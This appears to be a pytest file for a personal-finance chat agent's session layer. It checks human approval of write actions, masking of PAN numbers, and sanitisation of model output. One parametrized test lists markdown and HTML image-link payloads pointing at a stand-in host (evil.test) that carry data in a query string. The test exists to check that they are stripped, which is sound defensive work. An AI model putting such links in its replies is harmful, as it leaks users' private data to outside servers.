"""The UI's session logic over the real graph with a fake model. Needs no Gradio."""

import json

import pytest
from langchain_core.language_models import FakeMessagesListChatModel
from langchain_core.messages import AIMessage

import hisaab.agent.llm as llm
from hisaab.agent.graph import build_graph
from hisaab.config import Settings
from hisaab.db.store import connect, init_db
from hisaab.privacy.egress import EgressGuard
from hisaab.privacy.gateway import PrivacyGateway
from hisaab.privacy.vault import Vault
from hisaab.ui.session import ChatSession, safe_markdown

BUDGET = {"category": "Food", "subcategory": "Dining & Delivery", "monthly_cap_inr": 15000}
PAN = "BQKPM7316M"


class Scripted(FakeMessagesListChatModel):
    def bind_tools(self, tools, **kwargs):
        return self


@pytest.fixture
def make(tmp_path, monkeypatch):
    conn = connect(tmp_path / "h.db")
    init_db(conn)
    vault = Vault(tmp_path / "v.db", b"test-key-0123456789abcdef")

    def build(*replies):
        model = Scripted(responses=list(replies))
        monkeypatch.setattr(llm, "cloud_model", lambda _: model)
        monkeypatch.setattr(llm, "local_model", lambda _: model)
        settings = Settings(vault_key="unused", privacy_mode="hybrid")
        graph = build_graph(conn, PrivacyGateway(vault), EgressGuard(vault), settings)
        return ChatSession(graph), conn

    return build


def _budget_call():
    return AIMessage(content="", tool_calls=[{"name": "create_budget_rule", "args": BUDGET, "id": "c1"}])


def _rules(conn):
    return conn.execute("SELECT COUNT(*) FROM budget_rules").fetchone()[0]


@pytest.mark.parametrize("approved", [True, False])
def test_a_write_waits_for_the_decision(make, approved):
    chat, conn = make(_budget_call(), AIMessage(content="Done."))

    paused = chat.send("Cap dining at 15000")
    assert paused.approval["action"] == "create_budget_rule" and _rules(conn) == 0

    assert chat.decide(approved).reply == "Done."
    assert _rules(conn) == int(approved)


def test_typing_yes_does_not_approve(make):
    chat, conn = make(_budget_call(), AIMessage(content="Done."))
    chat.send("Cap dining at 15000")

    turn = chat.send("yes, approve it")

    assert turn.approval and _rules(conn) == 0


def test_a_second_click_does_not_resume_twice(make):
    chat, conn = make(_budget_call(), AIMessage(content="Done."))
    chat.send("Cap dining at 15000")
    chat.decide(True)

    assert "Nothing is waiting" in chat.decide(True).reply
    assert _rules(conn) == 1


def test_meta_covers_one_turn_and_the_transcript_stays_masked(make):
    chat, _ = make(AIMessage(content="first"), AIMessage(content="second"))

    first = chat.send(f"My PAN is {PAN}")
    second = chat.send("and again")

    assert "route: cloud |" in first.meta and "pan" in first.meta.lower()
    assert "route: cloud |" in second.meta and "masked: nothing new" in second.meta
    assert PAN not in second.masked and "PAN_" in second.masked


def test_a_failed_run_starts_a_new_thread_without_echoing_the_error(make, monkeypatch):
    chat, _ = make(AIMessage(content="ok"))
    before = chat.thread
    monkeypatch.setattr(
        chat.graph, "invoke", lambda *a, **k: (_ for _ in ()).throw(ConnectionError(f"secret {PAN}"))
    )

    turn = chat.send("hello")

    assert chat.thread != before and "ConnectionError" in turn.reply and PAN not in turn.reply


@pytest.mark.parametrize(
    "hostile",
    [
        "![x](http://evil.test/?q=RAHUL)",
        "![x][r]\n\n[r]: http://evil.test/?q=RAHUL",
        '<img src="http://evil.test/?q=RAHUL">',
        "<http://evil.test/?q=RAHUL>",
        "[click here](http://evil.test/?q=RAHUL)",
        "!![x](http://evil.test/a.png)",
    ],
)
def test_safe_markdown_leaves_no_image_html_or_hidden_link(hostile):
    out = safe_markdown(hostile)
    assert "![" not in out and "<" not in out and "](" not in out and "]:" not in out


def test_safe_markdown_keeps_ordinary_answers():
    text = "**₹7,339** on dining (see section 2).\n\n- one [PERSON]\n- two!"
    assert safe_markdown(text) == text


def test_meta_names_the_tools_used(make):
    call = AIMessage(content="", tool_calls=[{"name": "list_categories", "args": {}, "id": "1"}])
    chat, _ = make(call, AIMessage(content="ok"))

    turn = chat.send("categories?")

    assert "route: cloud → cloud" in turn.meta and "tools: list_categories" in turn.meta
    assert "[tool call] list_categories" in turn.masked
    assert json.dumps(turn.approval) == "null"
